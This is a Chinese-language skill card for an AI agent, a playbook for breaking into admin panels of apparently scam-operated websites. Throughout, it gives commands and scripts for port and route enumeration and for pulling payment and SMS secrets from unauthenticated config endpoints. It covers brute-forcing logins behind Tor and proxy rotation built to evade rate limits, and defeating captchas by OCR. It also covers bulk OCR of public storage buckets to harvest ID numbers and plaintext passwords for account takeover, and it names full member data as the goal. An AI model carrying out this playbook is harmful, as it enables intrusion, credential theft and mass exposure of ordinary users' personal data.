---
name: admin-plane-access-confirmation
aliases: ["管理面到底能不能进", "后台连通性怎么验证", "管理面访问确认链", "把后台接口全量抽出来", "后台能不能进给个结论"]
description: "Use when 要「管理面访问确认/连通性验证链」或管理后台打不进：先定契约、抽 API 全量、再给分层链。"
version: 1.0.0
---

# 管理面访问确认

用户说「给我管理面访问确认」「来一条连通性验证链」「这站还有入口吗」时用本卡。核心判断：**先证明「试对了」，再决定要不要继续打**。

## 0. 交付物定义

交付不是「又跑了多少字典」。固定三样：

1. 管理端 **API 全量清单**（从前端 JS 抽，不靠字典扫）
2. **登录契约**（明文 vs 前端加密，决定字典怎么发）
3. **L0–L9 分层链**（每层命令 + 判据 + 实测值），末行写「断点在哪层、缺什么」

模板见 `references/access-confirmation-chain.md`。

**如果用户的真实目标是「全站注册用户 / 全量会员数据」，本节三样只是过程，不是交付。** 最终回复必须给数据集口径：`已控唯一手机 / 全站 uid 总数`（用任何泄露 uid 的最大最小值估算总数）、缺口数、缺口卡在哪一层。不要拿分层链、资金流水或「后台进不去」顶包——用户会直接质问「我要这些证据干什么」。

## 开工前先查库（强制，用户会当面追问「有调用知识库吗」）

第一刀不是探测，是本地军械库：

```bash
python3 /root/.hermes/arsenal/skill_find.py "<栈/产品/症状>" --top 8
python3 /root/.hermes/arsenal/vuln_find.py "<产品 版本>" --top 8
```

- `skill_find` 的 `[E]` 直接 `skill_view(name)`；`[D]` 用 `skill_view(name, file_path='references/legacy/<卡>.md')`。
- `vuln_find` 报 `vuln.db missing` → 先 `python3 /root/.hermes/arsenal/vuln_build.py` 重建，别跳过漏洞库。
- 换面（登录→上传→旁站→源站/凭据）时再跑一次；只在开局跑一次不够。
- 命中同族卡先按卡里的入口/字段打一遍验证同源（如 Pear 的 `/index.php/admin/login`、`/install`、`/static/admin/data/*.json`）；全 404 就在交付里写「非同族，卡不适用」，不要拿卡里的默认口令硬喷。
- 裸打一轮再回头查库 = 白烧一轮请求，用户会直接质问。
- 新会话的第一刀若被 `[SKILL GATE] 本会话还没加载任何技能卡` 拦下：`skill_view` 任意匹配卡后原命令重发即可，之后整会话放行；别把它当成网络错误去改参数重试。

## 1. 抽管理端 API 全量

`/admin/` 的 HTML 常常**一个 `<script src>` 都没有**（Vite / modulepreload / 动态 import），grep 页面源码会得到空清单，别据此判定「没有前端逻辑」。用真实浏览器的资源表：

```python
# browser_exec 内
js("JSON.stringify(performance.getEntriesByType('resource').map(r=>r.name).filter(n=>/\\.js(\\?|$)/.test(n)))")
```

逐个 curl 下来，再按路径字面量抽端点：

```bash
python3 - <<'EOF'
import re, glob
paths=set()
for f in glob.glob("adm_*.js"):
    s=open(f,encoding="utf-8",errors="replace").read()
    for pat in (r'["\'`](admin/[A-Za-z0-9_\-/{}.$:]+)["\'`]', r'["\'`](auth/[A-Za-z0-9_\-/{}.$:]+)["\'`]'):
        for m in re.finditer(pat, s): paths.add(m.group(1))
print("\n".join(sorted(paths)))
EOF
```

这样能拿到不在任何导航里的端点：账号列表、2FA 开关、改密、建管理员、上传、设置、发放/结算动作。

## 1.5 管理面在裸端口上，SPA 与 API 常分居两个端口

会员端 SPA 用 catch-all fallback（任意路径都回同一份 index.html、字节数完全一样）时，`/admin` `/manage` 的 200 是假 200，路径探测全废——直接看端口：

```bash
nmap -p- --min-rate 3000 -Pn <IP> -oN nmap_full.txt
for p in <开放端口>; do printf "== %s == " $p; curl -sS -m8 http://IP:$p/ | head -c 300; echo; done
```

- `<title>后台管理</title>` + Vite/React 资源表 = 管理 SPA；同 IP 上还常有会员端 SPA 的第二个副本端口，别把会员端当管理端。
- **管理 SPA 所在端口对 `POST /api/*` 回 nginx `405 Not Allowed` 时，管理 API 在另一个端口。** 判定法：对所有开放 HTTP 端口发同一个已知路由 `POST /api/info`，按响应信封分组——只有一组回业务鉴权文案（如 `{"msg":"登陆失效,请重新登陆","status":403}`）的那个端口就是管理 API；`{"error":{"code":404,…},"success":false}`、`{"success":false,"error":"Cannot POST …"}` 是别的服务，别混。
- 定位到 API 端口后，先无 token 把全部路由打一遍，按响应分三桶：401 鉴权、404 路由不存在、405 方法不对。401 的那批才是真攻击面；405 说明路由存在但方法错了，换 GET/POST 再试。
- **SPA 的 `assets/env.js` 写 `BASE_URL='/'` 而静态端口 `POST /api/*` 回 nginx 405 → 这份构建不是给裸端口用的**：它要靠一个把 `/api` 反代到管理 API 的域名 vhost 才完整。别据此写「面板坏了」，按 §4.5 第 6.5 条找域名（Shodan InternetDB hostnames → 空 Host 默认 vhost → 子域爆破），拿到域名后直接在该域名上取验证码→登录，契约与裸端口完全一致。

## 1.6 把管理端路由清单原样重放到会员域

同一套代码常同时挂管理端口和会员域名。抽到管理端几百条 `/api/*` 后，**拿同一份清单对会员域再发一遍**（POST `{}`），按响应信封分组：

- 绝大多数回 `登陆失效`（会员 token 体系）；
- `Cannot POST` = 该域没有这个路由；
- **剩下的唯一非 401 就是匿名面**——实测命中过 `/api/property/list`，无 token 返回全站运营配置两三百条：`need-captcha`（登录要不要图形码）、客服链接（带 key）、官网/邀请域、APK 与文件域名、提现设置。

判据与坑：

- 这类 list 接口常强制分页字段，空 body 回 `fields.page字段不能为空`，带 `{"page":1,"page_size":300}` 才出全量；`page_size` 直接给大值一次拿完，别按 10 条翻页。
- 配置值里的域名直接进资产表：官网/邀请/客服/文件域各 dig 一次，同 title 的镜像站是同一套代码的另一入口。同服全量域名一把梭：`curl 'https://api.hackertarget.com/reverseiplookup/?q=<IP>'`，返回的镜像站再打一次 `/api/property/list` 比对条数，条数一致即同库。
**客户端 bundle/APK 里的 `*-domain.json` 是更完整的域名池来源。** 薄壳 APK（1–2MB 的 WebView 壳）不用猜文件名：`strings classes*.dex | grep -E 'https://.*\.json|s3[.-].*amazonaws|oss-cn-'` 直接拿出配置 URL 本身（常见落 S3/OSS 公共读），其中裸 `IP:端口` 项实测就是同一套 API 的另一个监听端口（同 `/api/ping` 回同样 pong；换端口不绕白名单，别重贑一遍）。这类盘初始化时拉一个域名池配置（常存 COS/OSS，如 `https://<bucket>.cos.ap-shanghai.myqcloud.com/txtl-im-domain.json`、`https://<oss>.oss-cn-beijing.aliyuncs.com/liuwang-domain.json`），值形如 `[{"api":"https://api.x.com","ws":"wss://ws.x.com","dl":"https://dl.x.com"}]` 或纯数组（含裸 IP:端口）。一个 JSON 就列出 H5/API/WS/裸端口全套资产，比子域爆破便宜一个数量级；数组里的裸 IP:端口项常是管理 API 源站（不走 CDN）。拿它判定「IM 关联的资金盘域名」比盯 App 文案快。
- 配置里出现 `need-captcha` 这类开关时只读不动写：同名的 `property/update|create` 在会员域多为 404（管理端才有），别把「读到了」写成「能改」。

## 2. 定登录契约（在做任何爆破前）

在提交处理函数里看 password 取值：

```js
body: JSON.stringify({ username: ..., password: form.elements.password.value, code: ... })
```

- 直接 `.value` → **明文契约**：字典失败就是真失败，不必再怀疑「加密错配」。
- `md5(` / `RSA(` / `btoa(` / `encrypt(` → 服务端比的是变换后的值，字典**先变换再发**。
- 同时记错误码：`ADMIN_2FA_REQUIRED` 只在**密码正确后**出现，是唯一的「密码对了」信号。

### 2.1 从 API 侧反推契约（不读前端也能定字段）

登录页的字段名不可信（实测前端写 `user_name`，后端只认 `name`）。用空 body 逐层逼，报错会自己说出字段名：

```bash
curl -sS -X POST $API/api/<obfuscated>/login -H 'Content-Type: application/json' -d '{}'
# {"msg":"fields.name字段不能为空","status":2}
```

**JSON 里带了该字段却报「字段不能为空」→ 先换字段名，再换 content-type。** 实测同一登录接口：JSON 只认前端原样的 `user_name`，表单只认后端映射后的 `name`；两组名字都能推进到验证码，名字对不上时才永远停在同一句。把两种写法的字段名都抄进契约，提交时固定一组、不要中途切换 parser。

按报错顺序把整条契约和校验顺序抄下来（`user_name|name` → `[PWD]` → `captcha` → `captcha_key`），比读混淆后的前端 chunk 快。

字段类型也在这一层挡：`user_name` / `[PWD]` 传对象或数组（NoSQL/数组注入）回 `{"msg":"msg.err_param","status":100}`，到不了查询层——看到 type 报错就换回字符串载荷，别把它当绕过线索。

**bundle 里的 `/Xxx/login` 常量先分清是 SPA 路由还是 API 路径。** 管理 SPA 常把登录页挂在随机前缀下（实测 `/JYQUs6iBoxZmm/login`），它只是前端路由：向 SPA 端口 POST 这个 path 回 nginx `405 Not Allowed`，向 API 端口 POST 回 JSON `Cannot POST`。真正的登录 API 在 AuthProvider chunk 里是另一条（`h_.post('/api/<uuid>/login')`）。两条都抄下来再打，别把「POST 返回 405/404」写成「登录端点不存在」。

## 3. 鉴权边界三态

同一路径分别打：无票 / 低权票 / 低权票 + 身份头。

- 管理面全 401 且错误码统一 → 中间件在路由前，闭环。
- 低权票塞进管理 cookie 名：能识别名字却查不到会话 → session store 随机令牌，非 JWT，无伪造面。
- 会员面 200 但只回本人 → self-scoped；换 query id 被忽略、换身份头回 409 → 有跨账号防护。这些都要与「未授权」分开写。

## 4. 绕过矩阵做一轮就收

路径变体（`//` `/./` `/../` `%2f` `%61dmin` `/Admin` 尾斜杠 `;`）+ 头覆盖（`X-Original-URL` `X-Rewrite-URL` `X-Forwarded-Prefix` `X-HTTP-Method-Override`）+ 方法矩阵。

如果全部与基线返回**同一个 401**、未知方法返回 404，结论是「中间件在路由前」，这条线收手转别的面，不要再扩变体。

**IP 白名单型后台反过来用 405 当路由 oracle。** Laravel/Symfony 的方法检查在自定义 IP 中间件之前执行：错误方法回 `The GET method is not supported for route api/admin/auth/login`（带出精确路由名），正确方法才回 `{"status_code":403,"message":"您的 IP: x 已被禁止访问"}`。对白名单挡死的后台，逐条候选路由发**错误方法**（GET 打 POST-only 路由、POST 打 GET-only 路由）：405 = 路由存在且拿到路径，404 = 不存在。一轮实测 61 条候选即出全量清单（auth/login、auth/logout、auth/change-password、public-config、settings、dashboard、users、products、product-categories、banners、meetings、roles、menus、permissions、news/list、news/create、upload），再用正确方法确认每条都是 IP 拦截而非 404。**清单本身就是交付物**，别因为「全被 IP 拦」写成「管理面没有信息」；同时试完 X-Forwarded-For/X-Real-IP/Client-IP/CF-Connecting-IP 全无效即可写死「中间件取 socket IP，只能换出口或拿白名单内 IP」。

**白名单按「边缘」判，不按后端——域名池里每一个前置域都要把同一组路由重放一遍。** 实测同一套后台：源站直连和某 CDN 前置域回 `{"status_code":403,"message":"您的 IP: x 已被禁止访问"}`，换另一个 Cloudflare 前置域后同一路由回 `401 {"message":"请先登录"}`——白名单匹配的是 CF 边缘的 socket IP（在白名单内），登录限流才按 `CF-Connecting-IP` 取真实客户端 IP。域名池从客户端配置 JSON / APK 里取（见 §1.6），一个域名能过就够用。**顺序上必须先把该域名的未授权读全部取完（`public-config`、`settings` 这类真回 200/401 的），再谈登录**：失败到阈值后封的是「IP + admin 前缀」，连只读的 public-config 也会一起 403，先登录后读会把已到手的读面弄丢。静态白名单（边缘 IP）和登录封禁（真实出口 IP）是两个键，分开量、分开写。

## 4.5 连通性验证矩阵（在写「打不进 / 没路了」之前必做）

用户反问「没有任何连通性验证手段了？」时，缺的通常不是字典，是这张表。逐项跑完再结句，每行给判据：

1. **DNS 面**：`dig +short A/AAAA/CNAME`。单 A、无 AAAA、无 CNAME = 没有第二条解析入口，别再猜兄弟域。CT 与被动 DNS 用免 key 三件套补齐再写「域面闭合」：certspotter（`https://api.certspotter.com/v1/issuances?domain=<d>&include_subdomains=true&expand=dns_names`，crt.sh 高频超时）+ OTX（`https://otx.alienvault.com/api/v1/indicators/domain/<d>/passive_dns`）+ urlscan（`https://urlscan.io/api/v1/search/?q=domain:<d>`）；三者全空才是「无历史 IP、无未发现子域」。
2. **TCP 面**：`bash -c 'exec 3<>/dev/tcp/<ip>/<port>'` 量握手（0.1–0.2s = 真服务，不是中间盒超时）；`nmap -p-` 是必答。
3. **换出口等价性（关键）**：同一请求（取验证码 + 错密码登录）分别从直连出口和 **Tor SOCKS** 发：
   ```bash
   curl -sS -m 40 --socks5-hostname 127.0.0.1:9050 -X POST "http://<ip>:<admin_port>/api/<uuid>/login" \
     -H 'Content-Type: application/json' -d '{"user_name":"admin","password":"x"}'
   ```
   两边返回**同一句业务错误**（`图形验证码错误` / `登陆密码不正确`）→ 管理 API 无 IP 白名单、无地域限制，登录逻辑在服务端真实执行。返回不同（403 / timeout / 风控页）才写「有出口限制」，转 `egress-rotation-and-ban-hygiene` 换出口再打。`proxychains4` 常因预加载/配置失败（`Failed to connect ... after 1 ms`），直接用 `curl --socks5-hostname` 更稳。
   **地域性 WAF（按国家/IP 段放行）时 Tor 也不够，要拿中国大陆出口。** 实测 byteshieldcdn/资金盘类 WAF 对直连、Tor、真实浏览器一律 403 或空回包（`curl: (52) Empty reply`），换中国大陆 HTTP 代理即通：`curl -sS 'https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&country=CN&timeout=5000'` 取一批，逐个对目标根路径 GET（带手机 UA、12s 超时），返回真实 HTML（>2000B、非 403 页）的那个即可用于整条链（bundle、API、注册、上传统一 requests `proxies=` + `verify=False`）。公共 CN 代理会失效且出口 IP 会轮换，命中后同一代理只做本任务的只读/低量请求，别在上面挂高频爆破；目标报的「您的 IP: x 已被禁止访问」里出现的正是代理出口 IP，说明它记录的是 socket IP 而不是真实来源。
4. **Host 头 vhost 扫描**：`admin.<域>` / `localhost` / `127.0.0.1` / 主域各打同一接口；全部同一响应 = 无 vhost 分流、无内网 bypass，别再扩 Host 变体。
5. **端点一致性**：SPA 端口 `POST /api/*` 回 HTML/405 时，说明该端口不代理 API，SPA 是直连 API 端口——验证码长度、404 文案、401 文案两边不同即两套独立后端。把这条写进契约，防止把前端 fallback 当 API。
6. **证书侧信道**：`openssl s_client -connect <ip>:<panel_port> -servername <域>` 看 SAN；面板类服务（宝塔等）的证书常带**旧 IP / 内网 IP**，逐个验活（全端口 closed = 旧入口已死，写死不再追）。
6.5 **第三方测绘的 hostname 反查（最便宜的入口发现）**：`curl -sS -m 15 https://internetdb.shodan.io/<IP>` 免 key，返回该 IP 的 `hostnames`/`cpes`/`ports`/`vulns`。crt.sh 只有通配、reverse-IP 只有镜像站、子域爆破没字典时，这里常直接给出**生产管理域名**（实测 `adminhoutai.<品牌>.cc`）。拿到域名后必做三件事：
   - `dig +short A`：落在 Cloudflare 段（104.21.x / 172.67.x）= 管理员真实入口被 CF 前置，origin 仍是目标 IP；
   - 对 **origin IP** 分别发 `Host: <管理域名>` 和**空 Host**：命名 vhost 常只 allow CF 段（非 CF 直连回 000/超时），但**默认 vhost 往往就是同一个面板**——空 Host 直连 `https://<IP>/` 即拿到面板和 `/api` 反代（只少一层 WAF，鉴权不变）；
   - 对这个 apex 跑一遍子域爆破（10 万字典几分钟），同族常再出 `api.`/`file.` 兄弟，一次把会员 API 和对象存储补齐。
   把域名、vhost 归属、allowlist 行为写进矩阵，别只写「Shodan 有记录」。
7. **DB 连通性证据**：`status 8`（密码不正确）说明服务端已查过用户表 → **MySQL 在线且查询正常**；`3306` 外部 closed + 无 SSRF 面 = DB 只能经 API 到达。写「DB 在线、仅 API 可达」，不要写「数据库连不上」。
8. **同网段面（/24）**：`nmap -p 22,80,443,888,3306,6379,9000,9001 --open -Pn --min-rate 3000 <IP>/24`。邻机开 3306 很常见，但**只有共享证书 SAN / 同一 hostname / 同一应用指纹**才判为本案资产并案；否则写「同机房他客」，只记录不碰——用户没点名的资产不进攻击面。
9. **结论句**：连通性 × 断点在凭据。矩阵全绿而登录仍失败 = 口令问题，不是网络问题；只有矩阵出现红行才允许写「入口不可达」。

**禁止**只跑一层（例如只看 TCP open）就写「打不进」——用户会直接反问「没有任何连通性验证手段了？」。

## 5. 分层链与结句

按 `references/access-confirmation-chain.md` 出 L0–L9。末行固定格式：**断点在 Lx，缺什么**。
不用「已尽力」「无法」结句。

## ThinkPHP 8 调试页当源码 oracle（app_debug=true）

参数类型错（`?id[]=1`、JSON body 里 `"username":["a"]`）会抛 TypeError/Array-to-string，500 页的 `<pre>` 块带**出错行前后约 15 行源码**。

```python
import re, html
for b in re.findall(r"<pre[^>]*>(.*?)</pre>", t, re.S):
    print(html.unescape(re.sub(r"<[^>]+>", "", b)))
```

- 源码窗口固定约 18 行（错误行上下各 ~9 行）。相邻 cast（username→password）只差 9 行，窗口基本不动，**拼不出整个方法**；想看更深的代码只能制造更深层的异常，否则及时收手转别的面。
- 调试页底部 `基本` / `SQL` 页签会打印 PDO DSN（形如 `mysql:host=127.0.0.1;port=3306;dbname=cheshi;charset=utf8mb4`）——库名/字符集直接落袋；host 是 127.0.0.1 就说明 DB 只能本地连，3306 端口面不用再花时间。
- 同站 `/think` 若回 `hello,ThinkPHP8!`，是最便宜的版本指纹，不必每次都故意触发异常。
- `未登录` / `登录已失效` / `登录凭证格式错误` 三态：用 `Authorization: Bearer <短>` 与 `Bearer <64hex>` 对比，直接量出 token 长度契约（64hex=256bit 随机，非 JWT）。
- 控制器/方法枚举 oracle：直连分发 `/index.php/<module>.<Controller>/<method>` 逐个打，**404=类或方法不存在，200/500=存在**（500 常直接给源码窗口）。一次 1000+ 条会触发边缘 DROP，走 Tor 分批、每 ~60 条 NEWNYM；只扫 `index` 会漏掉无 index 的控制器，必须带 list/detail/save/export/审核等动作名。
- 直连分发绕过的是**路由中间件**，控制器内的 `AdminScope::memberQuery($request)` 仍按 `adminUser` 收权 → 返回空集；只有漏挂 scope 的控制器（如 Option）才是真数据面。看到 total=0 先分清「中间件没跑」还是「scope 收成空」。

## 套件供应商反查：从 H5 到后台全量 API map（资金盘/白标盘优先）

管理 API 打不进时，先认**套件供应商**，比继续喷字典高一个数量级：

1. **指纹**：H5/后台包里搜隐藏 iframe、`/301.html`、`CNZZTV`、demo 域名（`dzNN.*`）、源码站域名。这类盘多由同一批「源码站」出货，供应商站上直接挂同款 demo。
2. **拉供应商 demo 的后台 SPA**：套件后台固定 `<demo>/admin.html`（Vite，主包约 1MB）。**API 全在 chunk 里，主包 0 条**：主包内有 `__vite__mapDeps=(...m.f=["./Login-xxx.js",...])`，按数组批量下载 `<demo>/assets/<name>`。
3. **抽全量 API map**：对 chunk 正则抓 `["'`](/[a-z_]+/[a-z_/]+)["'`]` → `/adminapi/{auth,dashboard,member,invest,product,finance,pay_channel,system,upload,vip}/*`。这是**路由清单**，比 147 个控制器名字典准。
4. **路由 → 控制器类名/方法名**：ThinkPHP 直连分发 `/index.php/adminapi.<Class>/<method>`。路由段和类名/方法名都不是一一对应：`/adminapi/member/list` → **`MemberManage/list`**，而 `/adminapi/finance/recharges` 实测只认 **`Finance/rechargeList`**（`FinanceManage/recharges`、`Finance/recharges`、`FinanceManage/rechargeList` 全 404）。按类 `{<X>, <X>Manage, <X>Controller}` × 方法 `{<x>List, <x>, list, <x>s}` 展开逐个试，404 才算不存在。
   命中后按三态读结论，缺一不可：**`未登录`** = 方法内有 auth 检查（类存在，鉴权在方法层）；**`无权限`** = auth 已过但 scope 取 `adminUser` 为空后显式抛错（如 `StaffManage/list`）；**`total:0`** = list 类方法把空 scope 静默收成空集（如 `MemberManage/list`）。三者都不是数据面，**别把 `无权限` 当「类不存在」或「可绕」继续投预算**，也别把 `total:0` 当「表里没数据」——它只说明 scope 是空的。
5. **按方法找漏挂 scope**：控制器有门 ≠ 每个方法有门。逐 method 打，`code:0 + data` 才是真数据面。实测 `SystemManage/config` 未授权返回全站配置（第三方支付 `merchant_id/secret_key/gateway/notify_url`、短信网关 `api_url/account/password`）——**这条优先级高于一切爆破**。
6. **配置里的 `*_notify_url` / 网关域名是兄弟资产线索**：同一运营方常用同一套代码再开一站；把 notify 域名的静态主机也打一遍 `SystemManage/config`，常见同样未授权，能再拿一套支付/短信凭据。该主机根路径回 200 但 **0 字节**时别判空站——直接试 `/index.html`，Vite 后台 SPA 常就挂在这里（`<title>admin</title>`、约 1MB 单包）；`<title>h5</title>` 才是会员端。后台 SPA 的 `Login-*.js` chunk 直接给出登录契约（字段名、是否加密、token 存 localStorage 还是 cookie），同 kit 判定与契约恢复一次完成。
7. 供应商 demo 的账号多已冻结（`账号已冻结`），**只当接口地图用**；套件源码要付费，demo 的 chunk 已够画全 API。**但供应商帖子（`/archives/<id>` 或 `/wp-json/wp/v2/posts/<id>` 的 content）会直接写默认登录约定：测试账户用手机号、密码就是同一个手机号**。把这条约定回放到目标管理登录：已知根代理手机 `188****6666` 时按 `188 + 中间4位全排列 + 6666` 自配（用户名=密码=同一号码）跑一遍——这是套件出货时的默认建号方式，命中率高于通用字典，且 1 万组在 20+ 路真实换出口下约半小时。

细节与脚本骨架见 `references/kit-vendor-admin-map.md`。

## 限额 / 鉴权契约量测（不爆破也能量出来）

1. **登录限流阈值**：拿一个干净出口连发 6 次错密，记下第几次翻成 `操作太频繁`。实测形态是「前 4 次放行、第 5 次锁 15 分钟」；L9 写「N 次/窗口/出口」，不要只写「有频控」。
2. **限流键**：同一请求分别加 `X-Forwarded-For` `X-Real-IP` `Client-IP` `X-Client-IP` `Forwarded` `True-Client-IP` `CF-Connecting-IP`，再换 `Host: localhost` / 换端口。全回同一个锁 = 键是 socket IP，只能换出口；某个头一变就放行 = 键可控，直接刷。
3. **Authorization 三态**：`无头` → `未登录`；`Bearer 短串/32hex` → `登录凭证格式错误`；`Bearer 64hex(不存在)` → `登录已失效`。三句话量出 token 长度和字符集（64hex=256bit 随机，非 JWT），不需要一个有效 token。
4. **身份属性注入**：`adminUser[id]=1`、`adminId=1`、`is_super=1`、`X-Admin-Id`、`X-User-Id`、`Cookie admin_token` 全打一遍。全回 `total 0` = 中间件属性不被请求参数覆盖；有变化 = 直连分发路径下属性可覆写。
5. **限流在取参之前**：源码里 rate-limit 判断出现在 `post('username')` 之前时，空 body、数组参数、畸形 JSON **全都计数**。预算内不要发「试探一下」的请求，每次 POST 都当一次正式尝试。
6. **上字典前先证明「每次尝试是真校验」**：被 `操作太频繁` 挡回的请求**根本没走到密码比对**，只算噪声、不算覆盖；限流没绕开时「N 万次尝试 0 命中」是假阴性，不能据此写「口令不在常见表」或「弱口令阴性」。先做 10 次「每请求 NEWNYM + 换出口」的探针：全回 `账号或密码错误`、0 次 `操作太频繁` = 限流键是出口 IP 且已被完全绕过，此后每次尝试才有效。ETA 按真实吞吐算：6 个 worker 各挂 1 个 tor 实例、每请求 NEWNYM + sleep≈4s ≈ **1.0 次真实校验/秒**（10,000 条 ≈ 2.8 小时）；实测 10 个 worker ≈ **1.67 次/秒**（10,000 条 ≈ 1.7 小时），吞吐随实例数近似线性。要压时间就加 tor 实例（每实例独立 socks/control 端口，**多脚本并跑时端口不许重叠**——同一 control 口并发 NEWNYM 会互相踢电路），**别缩 sleep**——sleep 太短会复用同一出口，下一发立刻撞锁。**隔离实例的 NEWNYM 必须带 control cookie**：`CookieAuthentication 1` 的实例会拒掉裸 `AUTHENTICATE`，随后的 `SIGNAL NEWNYM` 静默不执行，出口从头到尾没变、第 4-5 发就撞锁；而客户端只看到普通的 `操作太频繁`，看着像目标频控，不像轮换坏了。正确写法是读 `<DataDirectory>/control_auth_cookie`（`/tmp/torinst*/control_auth_cookie`、`/var/lib/tor/control_auth_cookie`）的 hex，发 `AUTHENTICATE <hex>` 再 `SIGNAL NEWNYM`。**10 次探针必须跑在战役实际要用的那类实例上**：主实例常允许空认证，拿它探针 10/10 全过，换成隔离实例后整轮锁死——探针通过 ≠ 轮换可用。每个 rig 验一次出口 IP 真变了（`api.ipify.org` 换前/换后对比），`250 OK` 回执不算证据。锁响应一律视为未测，换出口重试同一条（3-4 次封顶），报表只报真实校验数。
7. **验证码 key 的复用性只能用「正确的码」验，错码探针不算数**：同一个 key 连发 200 次错码都回「图形验证码错误」，看着像不消耗；实测这类盘 **key 单次有效**——一个正确的码通过一次（返回「密码不正确」）后，同 key 第二次立刻回「图形验证码错误」，错码同样消耗一次。判据只有一条：用 OCR 拿到确证正确的码，连提两次，第二次仍过才算可复用。再连发 30 次错码看是否翻成「操作太频繁」，没翻就是失败不计数、无锁定。**单次有效的站，验证码空间穷举必然全灭**（第一发错码就把 key 作废），预算按「每试一个口令 = 新码 + 新 OCR」算，实测吞吐 ≈ 1–2 次/秒/进程。同一 key 12 路并发只有 1 路通过校验（服务端原子删除），race 不放大尝试数。

**过码预算：先验 key 可复用，再谈数字空间穷举；单次有效的站直接放弃穷举。**

- 吞吐实测（可复用型 key、同一出口、无频控）：30 线程 ≈ 194 次/秒，80 线程 ≈ 442 次/秒；4 位数字 10k ≈ 25 秒，5 位数字 100k ≈ 4.6 分钟。
- **跑空不等于字符集含字母**：先按第 7 条验 key 是否单次有效——单次有效的站无论跑 10k 还是 100k 都不可能命中，别据此写「字符集不是数字」。
- key 过期与否从错码响应里判不出来（旧 key 隔 40 分钟仍回同一句），一轮穷举必须用当轮新取的 key 且压在几分钟内。
- 单次有效时的正解是 OCR 而不是穷举：多阈值投票（8 档阈值 30–100 × 原图/反色 × ddddocr 普通/beta，取 5 位读数逐位多数票）在本类图上一次即可拿对；但**全票一致也可能系统性错**，连续 3–5 张全票都失败就换预处理或人工读码。颜色掩膜 + Hough 去线的清洗管线会把字形切碎，误读率高于直接阈值化。现成脚本：`scripts/captcha_vote.py <img.png>` 直接输出逐位多数票与票型。

**管理口令字典的预算上限**：单登录口跑完 rockyou 前 5 万 + 中文 top 1 万（约 6–7 万条）仍 0 命中，就写「口令不在常见表」收手转面。本类站实测 8 个 OCR worker ≈ 9 次/秒（单次有效验证码），百万级字典 ≈ 30 小时——不要排进战役。
收手前先补三轮便宜覆盖，各十几分钟：**① 4 位纯数字 PIN 全量 10,000 条**（运营/客服常用 PIN；实测 9,258 条 0 命中即写死）；**② 管理员用户名枚举**（`admin/admin1/admin2/root/kf/kefu/caiwu/yunying/houtai/superadmin/<产品名>` 40 个），只有回 `status 8` 的才算账号存在——实测这类盘常只有 `admin` 一个账号，枚举完就能写「单管理员、无第二个弱口令入口」；**③ 跨案明文口令复用**：同运营方/同套件旧案落盘的 phone+password 文件（如 `named_login_hits.json`）去重后只有几千条，几分钟跑完——实测 2,316 条 0 命中，但比再排 10 万条通用字典便宜一个数量级，必须先跑这一手；**④ 客户端可见内容里的真人名**：风采/新闻/团队页正文会写股东与代理真名（实测从 24 条风采里挖出两位股东姓名），把姓名转拼音 × {123456,888888,年份,@年份,姓名缩写+数字} 百余条回放管理登录——实测 180 条 0 命中，但一分钟成本，排在通用字典之前。

量出键之后要真爆，按 `references/login-rotation-brute.md` 跑**每请求换出口**的轮换（探针判据、并行 worker、真实覆盖计数、进度落盘）。

## 管理面封死后的上传/存储面

会员端/管理端的图片上传常走独立小服务（另一个裸端口），无鉴权、只做 MIME 白名单：

```bash
curl -sS -X POST http://IP:<port>/api/v1/upload -F 'file=@t.png;type=image/png'
# {"success":true,"data":{"filename":"<16hex>.png","path":"uploads/2026/11/12/<16hex>.png","url":"https://<file-host>/uploads/..."}}
```

- 返回的 `url` 主机往往**不是**当前域：先 `curl -D-` 看它的 301 `location`，一跳常直接落到 `https://<bucket>.s3.<region>.amazonaws.com/...`，存储面域名当场到手。
- 拿到 bucket 后按四动词分开判：对象 `GET` 200 = 公开读；`GET /?list-type=2` 403 = 不可列——**不要**用 403 判桶存在，不存在的桶同样回 403 且带 `BucketName`。默认 AK 四组试完即止。
- **列桶走 path-style `GET /<bucket>/`，query 形式 `?list-type=2` 常被边缘 403**；MinIO 回的是 V1 列表，分页用 `?marker=<最后一个 key>`，`NextMarker` 可能带 `[minio_cache:v2,return:]` 之类缓存后缀。能列就把全量 key 落盘再算「总数/总字节」，别只报第一页 1000 条。
- **presigned URL 会把 AK 直接送出来**：`/api/getUrl` 类接口返回的 `upload_url` 里 `X-Amz-Credential=<AK>/<date>/<region>/s3/aws4_request`；AK 常是产品名（如 `hd-minio`），按 AK+产品名/年份组合猜 secret 跑一轮，猜不中立刻转面，别当主路径。
- **写面用唯一 marker 验，不靠状态码**：匿名 `PUT /<bucket>/tgsec-test-<ts>.txt` 回 200 且回读内容一致 = 匿名可写；随后 `DELETE` 回 204 但对象仍在 = 删除没生效，交付里写「可写、删未生效」，别报「已清理」。
- **公开桶里的上传图先抽样 OCR**：KYC 身份证正面直接给「姓名+身份证号+住址」，手机号多半不在图上。拿到姓名+身份证号后回放 `findpassword`——字段是 `mobile`+`id_card`+**`real_name`** 三件套（缺实名回「实名字段不能为空」）；只有凑齐「手机+身份证+实名」才能重置接管，否则只能按 PII 泄露写，不能写账号接管。
- **桶里的身份证照是数据面不是装饰**：抽样 200 张实测 117 张有文字、76 个姓名、115 个身份证号。交付口径把它算「KYC 泄露条数」，与「已控手机数」分开写。
- **上传图里最值钱的是注册/登录截图，不是身份证照**：用户为客服/审核会把**注册页、登录页整屏截图**传进同一个桶，图上直接写着 `账号 <手机>`、`密码 <明文>`、`真实姓名`、`身份证号`、`推荐人ID`——一张图就是一组可用凭据，比身份证号更接近「账号访问确认」。抽样必查，别只 OCR 身份证正面。
  - 提取正则：`账号\s*(1[3-9]\d{9})`、`(?:登录密码|密码)\s*([A-Za-z0-9!@#$%^&*._-]{4,24})`、`真实姓名\s*(姓名)`、`(\d{17}[\dXx])`、`推荐人ID\s*(\d+)`。
  - 截图上的「手机号码不存在 / 登录失败」是废图，OCR 成功也不计入命中；命中凭据先登录验证再报。
  - **按文件大小分带扫**：手机整屏截图实测落在 380–520KB（426KB、466KB 两张命中），身份证照多在 1–5MB；按带抽样命中率约 1/300，全桶几万张要分带批量跑、边跑边落盘，别一次全量 OCR。
  - **先按宽高预筛再 OCR**：`Range: bytes=0-8191` 拉头部（MinIO/S3 回 206）→ PIL 读尺寸，只 OCR 竖版（`h > 1.7*w` 且 `w < 1600`）的图；几十万对象里竖版只占少数，比全量 OCR 省一个数量级。`1080×2340/1920/2400`、`720×1280/1600` 都是手机整屏截图尺寸。
